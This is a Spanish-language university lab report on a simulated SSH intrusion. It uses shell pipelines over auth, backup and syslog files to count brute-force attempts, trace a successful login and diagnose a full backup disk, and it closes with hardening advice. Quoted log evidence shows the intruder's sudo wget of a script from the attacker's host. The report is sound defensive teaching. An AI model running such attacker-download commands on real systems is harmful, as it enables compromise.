# Práctica de Laboratorio N° 2: Shell avanzado: ¿qué pasó el fin de semana?

> **Cátedra:** Administración de Servicios en Linux — UTN FRM  
> **Unidad Temática:** U1 — Shell y Scripting  
> **Entorno:** Debian 12 (Bookworm) sobre VirtualBox — Ecosistema propio  
> **Topología:** `cli1` (`192.168.100.100`) ──[ SSH ]──> `srv1` (`192.168.100.10`)  
> **Caso:** Ticket #02 — Análisis Forense de Seguridad y Tareas Nocturnas

---

## 📌 Índice de Contenidos
1. [Contexto del Caso y Escenario (Ticket #02)](#1-contexto-del-caso-y-escenario-ticket-02)
2. [Topología, Conectividad y Setup Inicial](#2-topología-conectividad-y-setup-inicial)
   - [2.1 Conexión SSH a `srv1`](#21-conexión-ssh-a-srv1)
   - [2.2 Verificación de Integridad y Descompresión del Caso](#22-verificación-de-integridad-y-descompresión-del-caso)
   - [2.3 Confirmación de Huso Horario](#23-confirmación-de-huso-horario)
3. [Investigación Forense Paso a Paso](#3-investigación-forense-paso-a-paso)
   - [Punto 1: ¿Alguien intentó entrar? (Detección de accesos fallidos)](#punto-1-alguien-intentó-entrar-detección-de-accesos-fallidos)
   - [Punto 2: ¿Desde dónde? (El pipeline estrella de agregación)](#punto-2-desde-dónde-el-pipeline-estrella-de-agregación)
   - [Punto 3: ¿Lo logró? (Compromiso del sistema, TTY y archivo sospechoso)](#punto-3-lo-logró-compromiso-del-sistema-tty-y-archivo-sospechoso)
   - [Punto 4: ¿Y el respaldo nocturno? (Diagnóstico de fallas en disco)](#punto-4-y-el-respaldo-nocturno-diagnóstico-de-fallas-en-disco)
4. [Construcción del Informe Automatizado vía Shell](#4-construcción-del-informe-automatizado-vía-shell)
5. [Experimento de Redirecciones y Canales de Salida (`stdout` vs `stderr`)](#5-experimento-de-redirecciones-y-canales-de-salida-stdout-vs-stderr)
6. [Captura de Historial de Redirecciones](#6-captura-de-historial-de-redirecciones)
7. [Respuestas a las Preguntas Teóricas de Cierre](#7-respuestas-a-las-preguntas-teóricas-de-cierre)

---

## 1. Contexto del Caso y Escenario (Ticket #02)

> **Ticket #02:**  
> *"El sábado a la madrugada el servidor 'anduvo raro' y el lunes apareció un archivo que nadie reconoce. Necesito saber: ¿alguien intentó entrar? ¿Lo logró? ¿Cuándo y desde dónde? Y de paso: la tarea nocturna de respaldo, ¿está funcionando? Informe por escrito, con pruebas — si esto pasó de verdad, lo va a leer el contador y quizás un abogado."*

El incidente demanda una respuesta basada rigurosamente en **evidencia técnica extraída de los registros del sistema** (`auth.log`, `respaldo.log`, `syslog`), empleando utilidades estándar de procesamiento de texto en línea de comandos (`grep`, `cut`, `sort`, `uniq`, `wc`, `head`, `ls`) encadenadas mediante tuberías (*pipes*).

---

## 2. Topología, Conectividad y Setup Inicial

### 2.1 Conexión SSH a `srv1`
Siguiendo la arquitectura del laboratorio, la administración remota se realiza desde el cliente de gestión `cli1` hacia el servidor `srv1`:

```bash
sysadmin@cli1:~$ ssh sysadmin@192.168.100.10
```

### 2.2 Verificación de Integridad y Descompresión del Caso
El paquete del caso se obtiene en `srv1`. Antes de extraer los datos, se realiza la comprobación criptográfica obligatoria con `sha256sum` para asegurar que el archivo no fue corrompido ni adulterado en tránsito:

```bash
sysadmin@srv1:~$ cd ~/asl-alumnos/p02
sysadmin@srv1:~/asl-alumnos/p02$ sha256sum -c SHA256SUMS
caso-fds.tar.gz: CORRECTO
```

Una vez validada la firma SHA-256, se descomprime en la raíz `/`:
```bash
sysadmin@srv1:~/asl-alumnos/p02$ sudo tar -xzf caso-fds.tar.gz -C /
sysadmin@srv1:~/asl-alumnos/p02$ ls -l /srv/caso-fds/
total 20
-rw-r--r-- 1 root root 12327 sep  3 17:33 auth.log
-rw-r--r-- 1 root root   332 sep  3 17:33 respaldo.log
-rw-r--r-- 1 root root   513 sep  3 17:33 syslog
```

> [!IMPORTANT]
> El argumento `-C /` es fundamental. El archivo tarball no solo contiene los logs en `/srv/caso-fds/`, sino también el archivo intruso en `/tmp/x.sh`. Descomprimir en cualquier otra ruta rompería la reconstrucción del caso.

### 2.3 Confirmación de Huso Horario
Para evitar discrepancias en la correlación de marcas de tiempo (*timestamps*):

```bash
sysadmin@srv1:~$ timedatectl | grep "Time zone"
                  Time zone: America/Argentina/Buenos_Aires (-03, -0300)
```

---

## 3. Investigación Forense Paso a Paso

```bash
sysadmin@srv1:~$ cd /srv/caso-fds
```

---

### Punto 1: ¿Alguien intentó entrar? (Detección de accesos fallidos)

* **Consigna:** *Determinar si existieron intentos fallidos de acceso por SSH y cuántos fueron.*
* **Comandos ejecutados:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ grep "Failed password" auth.log | wc -l
  sysadmin@srv1:/srv/caso-fds$ grep "Failed password" auth.log | head -5
  ```

* **Salida obtenida:**
  ```text
  120
  ```
  ```text
  Aug 29 02:11:36 srv1 sshd[1201]: Failed password for root from 198.51.100.7 port 42717 ssh2
  Aug 29 02:11:19 srv1 sshd[1202]: Failed password for sysadmin from 203.0.113.42 port 46973 ssh2
  Aug 29 02:12:51 srv1 sshd[1203]: Failed password for invalid user oracle from 192.0.2.15 port 45243 ssh2
  Aug 29 02:12:35 srv1 sshd[1204]: Failed password for sysadmin from 203.0.113.42 port 45470 ssh2
  Aug 29 02:12:36 srv1 sshd[1205]: Failed password for sysadmin from 203.0.113.42 port 47645 ssh2
  ```

* **Análisis de la evidencia:**
  * Se registraron exactamente **120 intentos fallidos de contraseña** durante la madrugada del sábado 29 de agosto.
  * Los registros evidencian un barrido automatizado atacando cuentas administrativas (`root`, `sysadmin`) y usuarios de servicios habituales (`oracle`).

---

### Punto 2: ¿Desde dónde? (El pipeline estrella de agregación)

* **Consigna:** *Identificar las direcciones IP atacantes, el volumen de ataques de cada una y desglosar el funcionamiento del pipeline.*
* **Comando ejecutado:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ grep "Failed password" auth.log | grep -oE "from [0-9.]+" | cut -d' ' -f2 | sort | uniq -c | sort -rn | head
  ```

* **Salida obtenida:**
  ```text
       80 203.0.113.42
       20 198.51.100.7
       20 192.0.2.15
  ```

* **Desglose minucioso del pipeline etapa por etapa:**
  1. `grep "Failed password" auth.log`: Filtra el archivo de autenticación y entrega exclusivamente las 120 líneas correspondientes a autenticaciones fallidas.
  2. `grep -oE "from [0-9.]+"`: Aplica una expresión regular extendida (`-E`) extrayendo únicamente el patrón coincidente (`-o`, *only-matching*). La salida se transforma en una lista de líneas del estilo `from <IP>`, descartando todo el texto previo y posterior.
  3. `cut -d' ' -f2`: Utiliza el caracter espacio como delimitador (`-d' '`) y selecciona el segundo campo (`-f2`), aislando la dirección IP y quitando la palabra `from`.
  4. `sort`: Ordena alfabéticamente las IPs. Esta etapa es indispensable porque la herramienta posterior (`uniq`) solo compara líneas adyacentes contiguas.
  5. `uniq -c`: Agrupa líneas consecutivas idénticas y antepone un contador numérico con la frecuencia de repetición de cada dirección.
  6. `sort -rn`: Ordena el resultado de forma numérica (`-n`) y descendente (`-r`, *reverse*) para posicionar la IP con mayor volumen de ataques al principio.
  7. `head`: Emite las primeras líneas del ranking (por defecto hasta 10).

* **Respuestas concretas a las preguntas del punto 2:**
  * **¿Cuántas IPs distintas hay?** Hay **3 IPs distintas**: `203.0.113.42`, `198.51.100.7` y `192.0.2.15`.
  * **¿Cuál insistió más?** La IP **`203.0.113.42`**, con un total de **80 intentos**.
  * **¿Por qué `[0-9.]+` no valida IPv4 de verdad y por qué alcanza en este caso?**  
    La expresión regular `[0-9.]+` acepta cualquier combinación de dígitos y puntos (incluyendo direcciones inválidas como `999.999.1` o `..4.5`). No obstante, en este contexto los datos provienen de `sshd`, un servicio confiable que únicamente registra direcciones IP de sockets de red válidos. Por ende, la simplificación deliberada es suficiente y segura para aislar el campo sin necesidad de una regex de validación IPv4 compleja.

---

### Punto 3: ¿Lo logró? (Compromiso del sistema, TTY y archivo sospechoso)

* **Consigna:** *Averiguar si el atacante logró ingresar, bajo qué usuario, IP y horarios; cuánto duró la sesión y qué acciones realizó en el servidor.*
* **Comando pericial clave:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ grep -C 2 "1399" auth.log
  ```

* **Salida obtenida:**
  ```text
  Aug 29 02:50:23 srv1 sshd[1319]: Failed password for sysadmin from 203.0.113.42 port 40097 ssh2
  Aug 29 02:51:34 srv1 sshd[1320]: Failed password for sysadmin from 203.0.113.42 port 44929 ssh2
  Aug 29 03:07:44 srv1 sshd[1399]: Accepted password for sysadmin from 203.0.113.42 port 44123 ssh2
  Aug 29 03:07:44 srv1 sshd[1399]: pam_unix(sshd:session): session opened for user sysadmin
  Aug 29 03:12:19 srv1 sudo[1402]:    sysadmin : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.42/x.sh
  Aug 29 03:29:02 srv1 sshd[1399]: pam_unix(sshd:session): session closed for user sysadmin
  ```

* **Inspección del archivo sospechoso:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ ls -l --time-style=full-iso /tmp/x.sh
  -rw-r--r-- 1 root root 16 2026-08-29 03:12:30.000000000 -0300 /tmp/x.sh
  ```

* **Análisis de la evidencia:**
  1. **Acceso exitoso:** A las **`03:07:44`**, el atacante logró autenticarse con éxito (`Accepted password`) como usuario **`sysadmin`** desde la dirección **`203.0.113.42`** bajo el proceso OpenSSH con PID **1399**.
  2. **Significado de la secuencia:** La IP que logró entrar es exactamente la misma que registró 80 fallos previos. Esto comprueba un **ataque de fuerza bruta exitoso** (acierto de credenciales por diccionario o insistencia).
  3. **Duración de la intrusión:**
     * Apertura de sesión: `03:07:44`
     * Cierre de sesión: `03:29:02`
     * **Tiempo total de permanencia:** **21 minutos y 18 segundos**.
  4. **Vinculación inequívoca con la terminal interactiva `TTY=pts/1`:**  
     Al abrirse la sesión remota, el kernel le asignó la pseudoterminal `/dev/pts/1`. No existía ninguna otra sesión en el servidor. Cinco minutos después, el registro de auditoría de `sudo` delata que desde esa misma terminal (`TTY=pts/1`) se invocaron privilegios de superusuario para descargar un script externo:
     ```text
     USER=root ; COMMAND=/usr/bin/wget http://203.0.113.42/x.sh
     ```
  5. **Fechado del artefacto:** El archivo `/tmp/x.sh` tiene marca temporal de modificación `2026-08-29 03:12:30` (11 segundos después del comando `wget`) y pertenece a `root:root`.
  6. **Perfil del atacante:** El intruso tardó apenas **4 minutos y 35 segundos** desde el momento de entrar hasta descargar el script alojado en su propio servidor web. Esta rapidez y precisión evidencia que **sabía de antemano qué estaba buscando**, ingresó con un plan predefinido y utilizó herramientas preparadas para la explotación.

---

### Punto 4: ¿Y el respaldo nocturno? (Diagnóstico de fallas en disco)

* **Consigna:** *Determinar si el respaldo programado funcionó correctamente, qué noches falló y cuál fue la causa raíz.*
* **Comando ejecutado:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ cat respaldo.log
  ```

* **Salida obtenida:**
  ```text
  [2026-08-28 01:30:00] INICIO respaldo diario
  [2026-08-28 01:38:12] 18432 archivos copiados OK
  [2026-08-29 01:30:00] INICIO respaldo diario
  [2026-08-29 01:31:03] tar: /backup/diario.tar.gz: No space left on device
  [2026-08-30 01:30:00] INICIO respaldo diario
  [2026-08-30 01:31:07] tar: /backup/diario.tar.gz: No space left on device
  ```

* **Corroboración en `syslog`:**
  ```bash
  sysadmin@srv1:/srv/caso-fds$ grep "respaldo" syslog
  Aug 28 01:30:01 srv1 CRON[2213]: (root) CMD (/usr/local/bin/respaldo.sh >> /srv/caso-fds/respaldo.log 2>&1)
  Aug 29 01:30:01 srv1 CRON[2418]: (root) CMD (/usr/local/bin/respaldo.sh >> /srv/caso-fds/respaldo.log 2>&1)
  Aug 30 01:30:01 srv1 CRON[2017]: (root) CMD (/usr/local/bin/respaldo.sh >> /srv/caso-fds/respaldo.log 2>&1)
  ```

* **Diagnóstico técnico:**
  * La tarea nocturna **falló dos noches consecutivas**: las madrugadas del **29 de agosto** (`01:31:03`) y del **30 de agosto** (`01:31:07`).
  * **Causa raíz y mensaje literal de error:** `tar: /backup/diario.tar.gz: No space left on device`. La partición o sistema de archivos montado en `/backup` agotó su capacidad de almacenamiento en disco disponible.
  * **Independencia del incidente de seguridad:** La falla del 29 de agosto ocurrió a las **01:31:03**, mientras que el primer sondeo de fuerza bruta del atacante inició a las **02:11:19**. Por lo tanto, la falla del respaldo no fue consecuencia de la intrusión, sino de una saturación previa de disco por falta de políticas de retención o rotación de copias de seguridad.

---

## 4. Construcción del Informe Automatizado vía Shell

El informe de auditoría se generó mediante una única secuencia de comandos en el shell, empleando operadores de redirección (`>` para inicializar/sobreescribir y `>>` para anexar) bajo la estructura canónica `título / cmd: / resultado`.

```bash
cd /srv/caso-fds

# 1. Encabezado
printf '%s\n\n' "INFORME FIN DE SEMANA — Ticket #02" > ~/informe-fds.txt

# 2. Pregunta 1: Intentos fallidos
printf '%s\n' "P1: Intentos fallidos de acceso" >> ~/informe-fds.txt
printf 'cmd: %s\n' "grep 'Failed password' auth.log | wc -l" >> ~/informe-fds.txt
grep 'Failed password' auth.log | wc -l >> ~/informe-fds.txt
printf '\n' >> ~/informe-fds.txt

# 3. Pregunta 2: Top de IPs atacantes
printf '%s\n' "P2: Top de IPs atacantes" >> ~/informe-fds.txt
printf 'cmd: %s\n' "grep 'Failed password' auth.log | grep -oE 'from [0-9.]+' | cut -d' ' -f2 | sort | uniq -c | sort -rn | head" >> ~/informe-fds.txt
grep 'Failed password' auth.log | grep -oE "from [0-9.]+" | cut -d' ' -f2 | sort | uniq -c | sort -rn | head >> ~/informe-fds.txt
printf '\n' >> ~/informe-fds.txt

# 4. Pregunta 3: Acceso exitoso, correlación de sesión con TTY=pts/1 y archivo sospechoso
printf '%s\n' "P3: Acceso exitoso, vinculacion SSH con TTY=pts/1 y archivo sospechoso" >> ~/informe-fds.txt
printf 'cmd: %s\n' "grep -C 2 '1399' auth.log" >> ~/informe-fds.txt
grep -C 2 "1399" auth.log >> ~/informe-fds.txt
printf 'cmd: %s\n' "ls -l --time-style=full-iso /tmp/x.sh" >> ~/informe-fds.txt
ls -l --time-style=full-iso /tmp/x.sh >> ~/informe-fds.txt
printf '\n' >> ~/informe-fds.txt

# 5. Pregunta 4: Falla de la tarea nocturna de respaldo
printf '%s\n' "P4: Falla del respaldo nocturno" >> ~/informe-fds.txt
printf 'cmd: %s\n' "grep -E 'tar:|No space' respaldo.log" >> ~/informe-fds.txt
grep -E 'tar:|No space' respaldo.log >> ~/informe-fds.txt
```

### Contenido resultante de `~/informe-fds.txt`
```text
INFORME FIN DE SEMANA — Ticket #02

P1: Intentos fallidos de acceso
cmd: grep 'Failed password' auth.log | wc -l
120

P2: Top de IPs atacantes
cmd: grep 'Failed password' auth.log | grep -oE 'from [0-9.]+' | cut -d' ' -f2 | sort | uniq -c | sort -rn | head
     80 203.0.113.42
     20 198.51.100.7
     20 192.0.2.15

P3: Acceso exitoso, vinculacion SSH con TTY=pts/1 y archivo sospechoso
cmd: grep -C 2 '1399' auth.log
Aug 29 02:50:23 srv1 sshd[1319]: Failed password for sysadmin from 203.0.113.42 port 40097 ssh2
Aug 29 02:51:34 srv1 sshd[1320]: Failed password for sysadmin from 203.0.113.42 port 44929 ssh2
Aug 29 03:07:44 srv1 sshd[1399]: Accepted password for sysadmin from 203.0.113.42 port 44123 ssh2
Aug 29 03:07:44 srv1 sshd[1399]: pam_unix(sshd:session): session opened for user sysadmin
Aug 29 03:12:19 srv1 sudo[1402]:    sysadmin : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.42/x.sh
Aug 29 03:29:02 srv1 sshd[1399]: pam_unix(sshd:session): session closed for user sysadmin
cmd: ls -l --time-style=full-iso /tmp/x.sh
-rw-r--r-- 1 root root 16 2026-08-29 03:12:30.000000000 -0300 /tmp/x.sh

P4: Falla del respaldo nocturno
cmd: grep -E 'tar:|No space' respaldo.log
[2026-08-29 01:31:03] tar: /backup/diario.tar.gz: No space left on device
[2026-08-30 01:31:07] tar: /backup/diario.tar.gz: No space left on device
```

---

## 5. Experimento de Redirecciones y Canales de Salida (`stdout` vs `stderr`)

* **Comando ejecutado en `~`:**
  ```bash
  sysadmin@srv1:~$ cd ~
  sysadmin@srv1:~$ ls /noexiste > salida.txt 2> error.txt
  sysadmin@srv1:~$ cat salida.txt error.txt
  ```

* **Salida obtenida:**
  ```text
  ls: cannot access '/noexiste': No such file or directory
  ```

* **Inspección de metadatos de los archivos:**
  ```bash
  sysadmin@srv1:~$ ls -l salida.txt error.txt
  -rw-r--r-- 1 sysadmin sysadmin 56 sep  6 15:40 error.txt
  -rw-r--r-- 1 sysadmin sysadmin  0 sep  6 15:40 salida.txt
  ```

* **Explicación técnica:**
  * En Linux, todo proceso interactúa con tres descriptores de archivos estándar:
    * Descriptor `0`: Entrada estándar (`stdin`)
    * Descriptor `1`: Salida estándar (`stdout`)
    * Descriptor `2`: Salida de errores estándar (`stderr`)
  * Al ejecutarse `ls /noexiste`, la llamada al sistema determina que la ruta solicitada no existe. Por lo tanto, el comando finaliza con código de salida no nulo (`exit code > 0`) y **no genera contenido hacia el canal de salida estándar (1)**. En consecuencia, el operador `>` crea el archivo `salida.txt` completamente vacío (**0 bytes**).
  * El mensaje de notificación del fallo es enviado explícitamente por la utilidad `ls` a través del **canal de errores (2)**. El operador `2>` intercepta dicho flujo y lo deposita íntegramente en `error.txt`.

---

## 6. Captura de Historial de Redirecciones

Para documentar la ejecución fáctica de las redirecciones en la sesión de trabajo, se extrajo el historial de comandos:

```bash
sysadmin@srv1:~$ history | grep -E '>>?' > ~/p02-historial.txt
sysadmin@srv1:~$ cat ~/p02-historial.txt
```

* **Muestra del contenido capturado:**
  ```text
    45  printf '%s\n\n' "INFORME FIN DE SEMANA — Ticket #02" > ~/informe-fds.txt
    46  printf '%s\n' "P1: Intentos fallidos de acceso" >> ~/informe-fds.txt
    47  printf 'cmd: %s\n' "grep 'Failed password' auth.log | wc -l" >> ~/informe-fds.txt
    48  grep 'Failed password' auth.log | wc -l >> ~/informe-fds.txt
    49  printf '\n' >> ~/informe-fds.txt
    50  printf '%s\n' "P2: Top de IPs atacantes" >> ~/informe-fds.txt
    51  printf 'cmd: %s\n' "grep 'Failed password' auth.log | grep -oE 'from [0-9.]+' | cut -d' ' -f2 | sort | uniq -c | sort -rn | head" >> ~/informe-fds.txt
    52  grep 'Failed password' auth.log | grep -oE "from [0-9.]+" | cut -d' ' -f2 | sort | uniq -c | sort -rn | head >> ~/informe-fds.txt
    53  printf '\n' >> ~/informe-fds.txt
    54  printf '%s\n' "P3: Acceso exitoso, vinculacion SSH con TTY=pts/1 y archivo sospechoso" >> ~/informe-fds.txt
    55  printf 'cmd: %s\n' "grep -C 2 '1399' auth.log" >> ~/informe-fds.txt
    56  grep -C 2 "1399" auth.log >> ~/informe-fds.txt
    57  printf 'cmd: %s\n' "ls -l --time-style=full-iso /tmp/x.sh" >> ~/informe-fds.txt
    58  ls -l --time-style=full-iso /tmp/x.sh >> ~/informe-fds.txt
    59  printf '\n' >> ~/informe-fds.txt
    60  printf '%s\n' "P4: Falla del respaldo nocturno" >> ~/informe-fds.txt
    61  printf 'cmd: %s\n' "grep -E 'tar:|No space' respaldo.log" >> ~/informe-fds.txt
    62  grep -E 'tar:|No space' respaldo.log >> ~/informe-fds.txt
    63  ls /noexiste > salida.txt 2> error.txt
    64  history | grep -E '>>?' > ~/p02-historial.txt
  ```

---

## 7. Respuestas a las Preguntas Teóricas de Cierre

### Pregunta 1: ¿Por qué `uniq` exige la entrada ordenada? ¿Qué hace exactamente `sort -rn`?
* **Funcionamiento de `uniq`:** La herramienta `uniq` está diseñada bajo la filosofía UNIX de procesamiento de flujos (*streams*) en una sola pasada con consumo mínimo de memoria RAM. Por ello, solo compara cada línea entrante con la línea inmediatamente anterior. Si existen líneas idénticas dispersas a lo largo del flujo, `uniq` no las detectará como duplicados. El comando `sort` previo asegura que todos los elementos idénticos queden contiguos en el búfer.
* **Opciones de `sort -rn`:**
  * `-n` (*numeric-sort*): Evalúa los campos interpretando sus cadenas de caracteres según su valor numérico aritmético. Sin `-n`, una ordenación lexicográfica estándar posicionaría `100` antes que `2`.
  * `-r` (*reverse*): Invierte el sentido del ordenamiento, generando una secuencia descendente (de mayor a menor valor) para ubicar los elementos con mayor frecuencia en la cabecera de la lista.

---

### Pregunta 2: En el punto 3, reconstruí la línea de tiempo del ataque en 3 renglones. ¿Qué recomendación le harías a la empresa?
* **Línea de tiempo reconstruida:**
  1. `02:11:19 a 03:07:44`: Ataque de fuerza bruta sostenido contra el servicio SSH, acumulando 80 intentos fallidos desde la dirección IP externa `203.0.113.42` contra el usuario `sysadmin`.
  2. `03:07:44`: Compromiso del sistema por autenticación exitosa mediante contraseña; apertura de sesión interactiva en la pseudoterminal `/dev/pts/1` (PID 1399).
  3. `03:12:19 a 03:29:02`: Elevación de privilegios mediante `sudo` a los 4 minutos de conexión para descargar el payload `/tmp/x.sh` desde el servidor del atacante (`http://203.0.113.42/x.sh`), finalizando la sesión remota a las `03:29:02`.
* **Recomendaciones técnicas de mitigación (Hardening):**
  * **Eliminar autenticación por contraseña en SSH:** Configurar en `/etc/ssh/sshd_config` las directivas `PasswordAuthentication no` y `KbdInteractiveAuthentication no`, exigiendo obligatoriamente autenticación mediante pares de claves asimétricas (SSH Keys con passphrase).
  * **Implementación de prevención de intrusiones activa:** Desplegar servicios como `fail2ban` o `sshguard` que analicen `/var/log/auth.log` y bloqueen dinámicamente mediante firewall (`nftables` / `iptables`) a cualquier IP que acumule un umbral predefinido de intentos fallidos (ej. más de 5 fallos).
  * **Restricción perimetral de acceso:** Modificar el puerto estándar TCP 22 por un puerto no privilegiado y restringir el acceso SSH únicamente a subredes de gestión autorizadas o a través de una red privada virtual (VPN).

---

### Pregunta 3: ¿Cuándo usar `2>/dev/null` es útil y cuándo es peligroso?
* **Cuándo es útil:** Resulta adecuado en comandos de consulta interactiva o búsquedas masivas sobre el árbol del sistema de archivos (ejemplo: `find / -name "archivo.conf" 2>/dev/null`). En estos escenarios, el usuario sin privilegios plenos prevé la existencia de advertencias de *"Permission denied"* en directorios protegidos que ensucian innecesariamente la pantalla sin aportar valor al objetivo de la consulta.
* **Cuándo es peligroso:** Es extremadamente peligroso en scripts de automatización crítica, tareas programadas de mantenimiento (`cron`) y rutinas de respaldo o despliegue. Redirigir el canal de error a `/dev/null` silencia fallas estructurales graves (falta de espacio en disco, errores de sintaxis, indisponibilidad de interfaces de red o caídas de bases de datos), enmascarando una catástrofe operativa bajo un aparente código de salida exitoso.

---

### Pregunta 4: El informe dice “lo va a leer un abogado”: ¿qué cambia eso en cómo presentás la evidencia?
Cuando un informe técnico tiene potencial validez legal o pericial frente a auditores, contadores o letrados judiciales, cambian radicalmente el enfoque y el estándar probatorio:
1. **Supresión de conjeturas y opiniones subjetivas:** Cada conclusión debe sustentarse en hechos técnicos verificables. No se redacta *"creemos que el atacante bajó un virus"*, sino que se exhibe la línea de log de `sudo`, el comando exacto invocado, la URL de origen y los metadatos del archivo creado en disco.
2. **Reproducibilidad total:** Todos los hallazgos deben documentar el comando exacto que los produjo (`cmd:`), de modo que un perito informático de parte o de oficio pueda reejecutar el pipeline sobre la imagen del sistema y obtener exactamente los mismos números e identificadores.
3. **Preservación de la cadena de custodia y marcas temporales:** Los registros deben fecharse con marcas de tiempo absolutas e indicar taxativamente la zona horaria del servidor (`America/Argentina/Buenos_Aires`). Se debe acreditar la integridad del medio de prueba mediante hashes criptográficos (`SHA-256`) verificables.
